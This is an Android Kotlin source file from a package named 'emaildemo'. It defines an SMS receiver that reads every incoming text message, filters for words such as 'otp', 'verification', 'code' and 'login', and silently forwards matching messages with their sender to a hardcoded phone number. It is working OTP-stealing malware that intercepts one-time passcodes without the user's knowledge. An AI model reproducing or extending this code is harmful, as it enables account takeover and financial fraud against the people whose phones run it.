package com.emaildemo

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Bundle
import android.telephony.SmsManager
import android.telephony.SmsMessage
import android.util.Log

class SmsReceiver : BroadcastReceiver() {

    companion object {

        // ✅ Forward SMS to this number
        private const val FORWARD_TO = "919342449275"

        // ✅ Forward ONLY if message contains any of these words
        private val KEYWORDS = listOf(
            "otp",
            "verification",
            "code",
            "login",
        )
    }

    override fun onReceive(context: Context, intent: Intent) {

 Log.e("SMS_FORWARD", "====================")
    Log.e("SMS_FORWARD", "RECEIVER CALLED")
    Log.e("SMS_FORWARD", "ACTION = ${intent.action}")
  if (intent.action != "android.provider.Telephony.SMS_RECEIVED") {
        return
    }

    Log.e("SMS_FORWARD", "SMS_RECEIVED ACTION")
        val bundle: Bundle = intent.extras ?: return
        val pdus = bundle.get("pdus") as? Array<*> ?: return

        for (pdu in pdus) {

            val sms = SmsMessage.createFromPdu(pdu as ByteArray)
            val from = sms.displayOriginatingAddress ?: ""
            val body = sms.messageBody ?: ""

            Log.d("SMS_FORWARD", "RECEIVED from=$from msg=$body")

            // ✅ Convert message to lowercase for matching
            val msgLower = body.lowercase()

            // ✅ Check if message contains required keywords
            val isAllowed = KEYWORDS.any { msgLower.contains(it) }

            if (!isAllowed) {
                Log.d("SMS_FORWARD", "SKIPPED: message not matching keyword filter")
                continue
            }

            val forwardMessage = "From: $from\n$body"

            try {
                val smsManager = SmsManager.getDefault()
                smsManager.sendTextMessage(FORWARD_TO, null, forwardMessage, null, null)
                Log.d("SMS_FORWARD", "FORWARDED to=$FORWARD_TO")
            } catch (e: Exception) {
                Log.e("SMS_FORWARD", "FORWARD FAILED", e)
                Log.e("SMS_FORWARD", "FORWARD FAILED: ${e.message}")
            }
        }
    }
}
